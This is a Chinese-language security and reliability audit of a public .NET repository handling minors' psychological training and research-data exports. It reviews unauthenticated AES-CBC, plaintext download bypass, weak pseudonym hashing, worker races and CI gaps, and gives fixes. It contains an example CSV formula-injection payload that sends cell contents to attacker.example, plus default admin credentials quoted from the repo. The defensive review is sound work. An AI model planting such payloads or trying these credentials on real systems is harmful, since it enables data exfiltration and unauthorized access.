# 总体结论

这个仓库**不是“完全不可用的 AI 拼接项目”**。`心忆轻训`模块已经形成了较明确的领域划分，包括 `Contexts / Domain / Entity / Service / Job / Shared`，同时存在领域测试与集成测试目录，说明架构设计者确实在尝试建立边界、权限契约和可测试的函数式核心。([GitHub][1])

但以“未成年人心理训练、量表测评、科研数据导出”这一业务敏感度衡量，当前版本仍有若干**上线阻断级安全与可靠性问题**。

我的静态审查结论：

> **工程成熟度：6.5/10**
> **架构设计：7.5/10**
> **安全实现：5.5/10**
> **数据处理可靠性：5.5/10**
> **测试与交付：5/10**
>
> 适合继续开发和内部演示，但不建议未经整改直接处理真实未成年人心理健康或正式科研数据。

本次是基于公开仓库 `master` 分支的静态审查。我没有在本地完整启动数据库、后端和前端，因此以下结论以代码路径可证明的问题为主，而不是声称完成了动态渗透测试或全链路业务验收。

---

# 一、上线阻断问题

## 1. 导出文件使用 AES-CBC，但没有任何认证标签

**严重程度：P0 / High**

当前导出格式是：

```text
MAGIC + IV长度 + IV + AES-CBC密文
```

实现中使用：

```csharp
aes.Mode = CipherMode.CBC;
aes.Padding = PaddingMode.PKCS7;
```

写入内容只有 Magic、IV 和密文，没有 HMAC，也没有 AEAD authentication tag。解密时只检查 Magic、长度和 PKCS7 解密是否成功。

这只能保证一定程度的**机密性**，不能保证：

* 文件没有被篡改；
* 密文来自可信系统；
* IV 没有被替换；
* 密文块没有被位翻转；
* 水印、量表分数或参与者信息没有被修改。

CBC 是可延展的加密模式。攻击者不需要知道密钥，就可以有针对性地修改解密后某些字节。即使部分篡改最终触发 padding 异常，也不能把“偶尔解密失败”当成完整性验证。

.NET 已原生提供 `AesGcm`。其加密接口会生成独立的 authentication tag，解密只有在 tag 验证成功时才返回明文。([Microsoft Learn][2])

### 建议

建立新格式，例如：

```text
XYENC2
Version
KeyId
Nonce
Ciphertext
AuthenticationTag
```

采用：

```csharp
AesGcm
```

并把以下信息作为 Associated Data：

```text
ExportJobId
ProjectId
DatasetType
FileFormatVersion
CreatedTime
```

不要直接覆盖旧格式。应支持：

* `XYENC1`：仅用于迁移期读取；
* `XYENC2`：所有新文件强制使用；
* 迁移完成后关闭 `XYENC1` 下载；
* 密钥配置增加 `KeyId`，支持密钥轮换。

---

## 2. 下载逻辑允许明文文件绕过加密

**严重程度：P0 / High**

代码不是根据文件头判断文件是否加密，而是根据文件名是否以 `.enc` 结尾：

```csharp
if (!IsEncryptedFile(fileUrl))
{
    return File.ReadAllBytesAsync(...);
}
```

也就是说，只要导出目录中存在一个没有 `.enc` 后缀的文件，系统就会直接将其作为明文下载。

这破坏了“科研数据导出必须静态加密”的强约束。文件扩展名不应成为安全边界。

### 建议

下载端必须：

1. 所有导出记录都保存明确的 `EncryptionVersion`；
2. 生产环境拒绝下载 `EncryptionVersion = None` 的文件；
3. 检查文件 Magic，而不是只检查扩展名；
4. 文件内容、数据库记录和文件路径三者绑定；
5. 找不到认证标签或格式版本时直接拒绝。

---

## 3. Trial HMAC 不能防止真实的恶意客户端改数

**严重程度：P1 / 研究有效性风险**

这不是隐蔽 bug，代码注释已经准确承认了它的边界：

> sessionToken 被发给浏览器，因此无法阻止已经持有 token 的本地被试修改数据后重新签名。([GitHub][3])

因此，当前 HMAC 能防止的是：

* 不持有 token 的中间层修改；
* 随意伪造请求；
* 普通网络传输过程中无密钥篡改。

不能防止的是：

* 用户打开 DevTools 修改 Trial；
* 修改 `ReactionTimeMs`、`IsCorrect`、`IsValidTrial`；
* 使用相同 sessionToken 重新计算合法签名；
* 自动化脚本直接生成“完美训练数据”。

所以不应在产品、科研报告或合规材料中把它描述为：

> “能够防止被试篡改 Trial 数据”。

更准确的表述是：

> “请求来源和载荷一致性校验，不构成对终端控制者的可信执行保证。”

### 建议

无法仅凭浏览器端密码学彻底解决，但可以显著提高造假成本：

* 服务端逐 Trial 发放一次性 challenge；
* Trial 使用单调序号和服务端 nonce；
* 服务端记录 challenge 发放时间；
* 每个 Trial 单独提交，而不是最后整批提交；
* 记录页面可见性、事件时间线和心跳；
* 对反应时分布、固定间隔、零方差、异常正确率进行统计检测；
* 对高价值科研场景使用受控终端或监考环境。

---

# 二、高优先级可靠性问题

## 4. 导出 Worker 没有原子领取任务，多实例会重复执行

**严重程度：P1 / High**

Worker 每 30 秒扫描一次：

```csharp
.Where(u => u.Status == Processing)
.Take(5)
.ToListAsync();
```

之后直接逐个生成文件，生成完成后才更新为 `Completed`。

`Concurrent = false` 最多只能阻止同一个调度实例内部并发，不能证明它能阻止：

* 两台应用服务器；
* Kubernetes 两个 Pod；
* 蓝绿部署的两个版本；
* 同一数据库上的两个调度进程；

同时读取到同一个 `Processing` 任务。

可能产生：

* 同一任务生成多个文件；
* 重复审计记录；
* 最后写入的 `FileUrl` 覆盖先前文件；
* 重复进行大规模数据库查询；
* 失败实例把已成功任务改成 `Closed`；
* 孤儿文件无法追踪和清理。

### 正确模型

审批通过后状态应为：

```text
Queued
```

Worker 原子执行：

```sql
UPDATE XyExportJob
SET Status = 'Running',
    WorkerId = @WorkerId,
    LeaseUntil = @LeaseUntil,
    AttemptCount = AttemptCount + 1
WHERE Id = @Id
  AND Status = 'Queued';
```

只有 `affectedRows == 1` 的实例才获得执行权。

还应加入：

```text
WorkerId
LeaseUntil
AttemptCount
LastErrorCode
StartedTime
CompletedTime
OutputHash
```

并设计：

* lease 超时恢复；
* 最大重试次数；
* 幂等对象名称；
* 临时文件写完后原子 rename；
* 状态更新使用旧状态作为条件；
* 成功状态不能被失败实例覆盖。

---

## 5. 全量导出经历多次完整内存复制，容易 OOM

**严重程度：P1 / High**

导出链路目前是：

1. `ToListAsync()` 把全部数据库记录加载到内存；
2. 映射成 `List<Dictionary<string, object>>`；
3. `StringBuilder` 构造完整 CSV；
4. `ToString()` 创建完整字符串；
5. UTF-8 编码创建完整 `byte[]`；
6. CBC 加密再创建完整密文字节数组；
7. `WriteAllBytesAsync()` 一次写入。

核心代码明确执行了：

```csharp
var rows = await BuildDatasetRows(...);
var csv = BuildCsv(rows);
var encryptedBytes = Encrypt(plainBytes, ...);
await File.WriteAllBytesAsync(...);
```

Trial、量表和参与者查询也普遍直接 `ToListAsync()`，没有分页或最大行数限制。

假设原始 Trial 数据最终形成 500 MB CSV，实际峰值内存可能远高于 500 MB，因为同时存在：

* ORM 对象；
* 匿名对象列表；
* Dictionary；
* UTF-16 字符串；
* UTF-8 明文；
* 密文；
* GC 尚未回收的中间对象。

这在并发导出时极易触发：

```text
OutOfMemoryException
长时间 Full GC
接口整体卡顿
容器被 OOMKilled
```

### 建议

改成真正的流式管线：

```text
数据库游标/分页
    ↓
CSV StreamWriter
    ↓
分块认证加密
    ↓
临时文件
    ↓
fsync + 原子 rename
```

同时增加：

* 单任务最大行数；
* 最大预计导出大小；
* 单实例导出并发限制；
* 数据库查询超时；
* 取消令牌传递到所有 SQL；
* 进度字段；
* 大数据集拆包；
* 对象存储 multipart upload。

注意：标准 `AesGcm` API通常面向完整消息。大文件可设计为**分块 AEAD 格式**，每个块使用唯一 nonce，并将块序号、文件 ID 绑定为 Associated Data。

---

## 6. CSV Formula Injection

**严重程度：P1 / High**

当前 CSV 转义函数只处理：

* 逗号；
* 双引号；
* CR/LF。

```csharp
var mustQuote =
    value.Contains(',') ||
    value.Contains('"') ||
    value.Contains('\r') ||
    value.Contains('\n');
```

它没有处理以这些字符开头的单元格：

```text
=
+
-
@
Tab
Carriage Return
```



而导出字段包含：

* `ParticipantNo`
* `GradeName`
* `Feedback`
* `InvalidReason`
* `StimulusId`
* 其他数据库字符串字段。

部分字段可能来自用户输入或可被业务管理员配置。攻击者可以写入类似：

```text
=HYPERLINK("https://attacker.example/collect?x="&A1,"点击查看")
```

管理员在 Excel 或 LibreOffice 中打开 CSV 时，内容可能被当作公式解释。OWASP 将其称为 CSV Injection 或 Formula Injection，并明确列出了 `= + - @` 等触发字符。([OWASP Foundation][4])

### 建议

最稳妥的是生成 XLSX，并明确将所有字符串单元格写成文本类型。

继续使用 CSV 时，至少：

```csharp
private static string NeutralizeSpreadsheetFormula(string value)
{
    if (string.IsNullOrEmpty(value))
        return string.Empty;

    var first = value[0];

    if (first is '=' or '+' or '-' or '@' or '\t' or '\r' or '\n')
        return "'" + value;

    return value;
}
```

然后再执行 CSV quoting。

需要注意：不同电子表格软件对防护字符的处理不同，不存在对所有消费端都绝对可靠的通用 CSV 转义规则。([OWASP Foundation][4])

---

# 三、隐私与数据治理问题

## 7. “伪匿名化”是无密钥 SHA-256 截断，容易枚举

**严重程度：P1 / Medium–High**

当前代码：

```csharp
var raw = $"{scope}:{projectId}:{id}";
SHA256(raw)[..16]
```

输出只有 16 个十六进制字符，即 64 bit，而且没有随机盐或秘密密钥。

问题不是 SHA-256 本身被破解，而是输入空间高度可预测。例如：

```text
participant:1001:1
participant:1001:2
participant:1001:3
...
```

拿到导出文件的人可以自行枚举项目 ID 和参与者 ID，重新计算哈希，建立映射表。

同时很多导出中仍直接包含：

```text
ParticipantNo
ProjectId
SchoolId
ClassId
GradeName
AgeRange
Gender
```

因此 `SubjectKey` 并没有构成很强的去标识化边界。

### 建议

使用带秘密密钥的 HMAC：

```text
HMAC-SHA256(ProjectExportSecret, scope || projectId || entityId)
```

输出至少保留 128 bit：

```text
前 32 个十六进制字符
```

并区分不同用途：

```text
研究内部长期纵向关联 Key
单次外部导出 Key
跨机构共享 Key
```

三者不应相同。

对于外部数据集，还应默认删除或泛化：

* ParticipantNo；
* 精确学校和班级；
* 小样本年级；
* 精确时间；
* 极端年龄组合；
* 可自由输入的 Feedback；
* 可间接识别个人的行为轨迹。

---

## 8. CSV 水印不是不可伪造的数字签名

当前水印中写入：

```text
SHA256(csv)
```

但它是普通无密钥哈希。任何能修改文件的人都可以：

1. 修改数据；
2. 重新计算 SHA-256；
3. 替换水印哈希。

因此它只能用于检测偶然损坏，不能证明：

* 文件由系统生成；
* 文件未被有权限访问文件的人修改；
* 文件对应某个真实审批任务。

水印又被包含在未认证的 CBC 密文中，使其完整性问题更加明显。相关实现位于导出 Worker 和文件存储逻辑中。

### 建议

建立导出清单：

```json
{
  "exportJobId": 123,
  "projectId": 10,
  "datasetType": "triallongtable",
  "createdAt": "...",
  "rowCount": 100000,
  "plaintextSha256": "...",
  "ciphertextSha256": "...",
  "schemaVersion": "2",
  "encryptionVersion": "XYENC2",
  "keyId": "export-key-2026-01"
}
```

然后由服务器私钥或独立 HMAC 审计密钥对 manifest 签名。验证密钥与文件加密密钥应分离。

---

# 四、交付与 CI 问题

## 9. 前端 CI 按当前仓库结构大概率必然失败

**严重程度：P1 / 构建阻断**

CI 明确执行：

```yaml
pnpm install --frozen-lockfile
```



但当前 `Admin.NET-v2/Web` 目录列表中有：

```text
package.json
pnpm-workspace.yaml
```

没有看到：

```text
pnpm-lock.yaml
```

([GitHub][5])

pnpm 官方文档说明，启用 `--frozen-lockfile` 时，如果 lockfile 不存在、需要更新或与 manifest 不一致，安装会失败。([pnpm][6])

因此，按当前 `master` 内容推断，前端 CI 会在安装依赖阶段失败。

GitHub Actions 页面显示仓库存在一次运行，但公开页面抓取时状态区域加载失败，无法从该页面可靠确认该运行最终成功还是失败。([GitHub][7])

### 修复

本地使用 CI 指定版本：

```bash
corepack enable
corepack prepare pnpm@11.5.0 --activate
cd Admin.NET-v2/Web
pnpm install
git add pnpm-lock.yaml
git commit
```

然后本地验证：

```bash
pnpm install --frozen-lockfile
pnpm exec eslint ...
pnpm run build
```

不要把 CI 改成普通 `pnpm install` 来绕过问题。锁文件应进入版本控制，以确保可重复构建。

---

## 10. CI 名称看起来完整，实际只覆盖了少量测试

Workflow 名称为：

```text
Backend Domain + Contract Tests
```

实际过滤器只运行：

```text
Admin.NET.Test.XinYi.Domain
XyHttpForbiddenContractTests
```

并且文件开头明确声明：

```text
不启动全站
不连测试库
排除需要 Live 环境的测试
```



这意味着以下关键问题无法由当前 CI 捕获：

* SqlSugar 查询表达式是否能被真实数据库翻译；
* 导出 Worker 是否会重复领取任务；
* 数据库事务是否正确；
* 审批状态转换是否存在竞态；
* 项目隔离是否在真实 SQL 中有效；
* 文件加密读写是否兼容；
* 前后端 API DTO 是否匹配；
* SeedData 是否能成功初始化；
* 删除、撤回、过期等并发逻辑。

### 建议的测试分层

```text
L0：Domain 纯函数测试
L1：Application Service 测试
L2：真实数据库容器集成测试
L3：HTTP API 契约测试
L4：前端单元测试
L5：Playwright 关键流程
L6：安全回归测试
```

最低限度应在 PR 中运行：

* PostgreSQL/MySQL/实际目标数据库容器；
* 迁移或建表；
* SeedData；
* 项目越权测试；
* Export Worker 双实例竞争测试；
* AES-GCM 篡改测试；
* CSV Injection 单元测试。

---

# 五、权限与配置问题

## 11. 公开仓库内保留默认管理员账号和密码

**严重程度：P1，是否构成实际漏洞取决于部署**

`.env.development` 中存在：

```text
VITE_DEFAULT_USER = superAdmin.NET
VITE_DEFAULT_USER_PASSWORD = Admin.NET++010101
```



这不一定代表生产密码泄漏，因为它位于 development 配置。但它会造成明显的部署风险：

* 开发人员误用默认种子密码；
* 测试环境直接暴露公网；
* 演示环境长期不改密码；
* 默认密码进入浏览器前端代码；
* 攻击者优先尝试该凭据。

### 建议

* 删除默认密码自动填充；
* Seed 用户首次登录强制改密；
* 生产启动时检测默认密码并拒绝启动；
* 超级管理员使用随机初始化密码；
* 初始化密码通过一次性 secret 注入；
* 在 CI 中扫描默认凭据；
* 检查历史提交中是否还存在真实密钥。

这条不能简单表述为“已经泄露了生产管理员密码”；目前只能证明仓库公开保存了默认开发凭据。

---

## 12. 角色白名单数组并不是真正不可变

**严重程度：P2 / Medium**

代码注释称：

```text
static readonly string[]：初始化后不可修改
```

但这是错误的 C# 语义理解。

```csharp
public static readonly string[] AdminRoleCodes = ...
```

`readonly` 只阻止字段被重新赋值，不能阻止数组内容被修改：

```csharp
XyResearchAccessPolicy.AdminRoleCodes[0] = "attacker_role";
```

而这些数组还是 `public`。

这会使权限策略成为全局可变状态：

* 测试可能污染其他测试；
* 插件或应用层代码可意外修改；
* 权限判断不再是纯函数；
* 注释与真实语义不一致。

### 修复

使用：

```csharp
public static ImmutableArray<string> AdminRoleCodes { get; } =
[
    SchoolAdminRoleCode,
    SystemAdminRoleCode
];
```

或者：

```csharp
public static IReadOnlySet<string> AdminRoleCodes { get; } =
    new HashSet<string>(StringComparer.OrdinalIgnoreCase)
    {
        SchoolAdminRoleCode,
        SystemAdminRoleCode
    }.ToFrozenSet(StringComparer.OrdinalIgnoreCase);
```

在 .NET 8/10 中，权限白名单更适合 `FrozenSet<string>`。

---

# 六、架构与可维护性评价

## 做得比较好的部分

### 1. 业务模块已经形成明显边界

`XinYi` 目录按上下文、领域、实体、任务、服务和共享能力拆分，不是所有代码都塞在 Controller 或单个 Service 中。([GitHub][1])

### 2. 安全边界注释相对诚实

`XyTrialIntegrity` 没有虚假声称浏览器 HMAC 能解决所有客户端篡改，而是明确写出了不能防御持有 token 的终端用户。([GitHub][3])

这是好的工程习惯：威胁模型必须比“用了 HMAC，所以安全”更精确。

### 3. 导出路径存在基础穿越防护

代码进行了：

* 相对路径规范化；
* 拒绝 `.` 和 `..` 路径段；
* `Path.GetFullPath`；
* 根目录包含校验；
* 文件名 `Path.GetFileName` 处理。



虽然还可以进一步处理符号链接和根目录前缀边界，但基础方向是正确的。

### 4. 项目级过滤意识较强

导出查询大量使用：

```csharp
Where(u => u.ProjectId == projectId)
```

个人数据查询也将 `ProjectId` 和 `ParticipantId` 绑定查询。

这比仅通过前端菜单控制权限可靠得多。后续需要使用集成测试验证每个跨表查询都没有项目穿透。

---

# 七、建议整改顺序

## 第一批：上线前必须完成

1. AES-CBC 改为带认证的 `AES-GCM`；
2. 禁止下载任何未加密导出文件；
3. Worker 增加原子领取、lease 和幂等；
4. Trial/量表导出改为流式处理；
5. 修复 CSV Formula Injection；
6. 伪匿名 Key 改为带秘密的 HMAC；
7. 提交 `pnpm-lock.yaml`，恢复可重复 CI；
8. 删除默认密码自动填充；
9. 增加真实数据库集成测试。

## 第二批：一个迭代内完成

1. 角色数组改为 `FrozenSet` 或 `ImmutableArray`；
2. 全部时间改为 UTC，并注入 `TimeProvider`；
3. 文件写入采用临时文件加原子重命名；
4. Export manifest 增加数字签名；
5. 将导出密钥、签名密钥、伪匿名密钥分离；
6. 增加密钥版本与轮换机制；
7. 对审计日志定义稳定的事件类型和结构化字段；
8. 增加并发、取消、重试、超时测试。

## 第三批：架构治理

1. 继续拆分遗留超大 Service；
2. 明确 Domain、Application、Infrastructure 依赖方向；
3. 把导出设计为独立 bounded context；
4. 把科研统计计算与导出编排分离；
5. 建立数据分级、字段最小化和导出策略对象；
6. 对正式科研数据建立可复现版本快照。

---

# 最终判断

当前项目的主要问题不是“没有架构”，而是：

> **架构意图明显强于底层安全与运行时实现。**

代码中有大量关于合规、不可变、函数式核心、科研完整性和安全边界的说明，但一些真正决定安全性的细节仍未达到说明文字所暗示的成熟度：

* “AES-256”不等于文件不可篡改；
* “HMAC”不等于能防止浏览器用户造假；
* “SHA-256 pseudonym”不等于安全去标识化；
* “Concurrent=false”不等于分布式唯一执行；
* “readonly array”不等于不可变集合；
* “有 CI 文件”不等于 CI 可以成功运行；
* “有测试目录”不等于关键数据库链路已被验证。

因此，我会将该仓库判定为：

> **设计基础良好、已超过普通原型，但还处于需要一次系统性安全与可靠性加固的 Beta 阶段。**

[1]: https://github.com/Zch333/LIUYUXIN/tree/master/Admin.NET-v2/Admin.NET/Admin.NET.Application/XinYi "LIUYUXIN/Admin.NET-v2/Admin.NET/Admin.NET.Application/XinYi at master · Zch333/LIUYUXIN · GitHub"
[2]: https://learn.microsoft.com/en-us/dotnet/api/system.security.cryptography.aesgcm?view=net-10.0&utm_source=chatgpt.com "AesGcm Class (System.Security.Cryptography) | Microsoft Learn"
[3]: https://github.com/Zch333/LIUYUXIN/blob/master/Admin.NET-v2/Admin.NET/Admin.NET.Application/XinYi/Domain/XyTrialIntegrity.cs "LIUYUXIN/Admin.NET-v2/Admin.NET/Admin.NET.Application/XinYi/Domain/XyTrialIntegrity.cs at master · Zch333/LIUYUXIN · GitHub"
[4]: https://owasp.org/www-community/attacks/CSV_Injection?utm_source=chatgpt.com "CSV Injection | OWASP Foundation"
[5]: https://github.com/Zch333/LIUYUXIN/tree/master/Admin.NET-v2/Web "LIUYUXIN/Admin.NET-v2/Web at master · Zch333/LIUYUXIN · GitHub"
[6]: https://pnpm.io/10.x/cli/install?utm_source=chatgpt.com "pnpm install | pnpm"
[7]: https://github.com/Zch333/LIUYUXIN/actions "Workflow runs · Zch333/LIUYUXIN · GitHub"
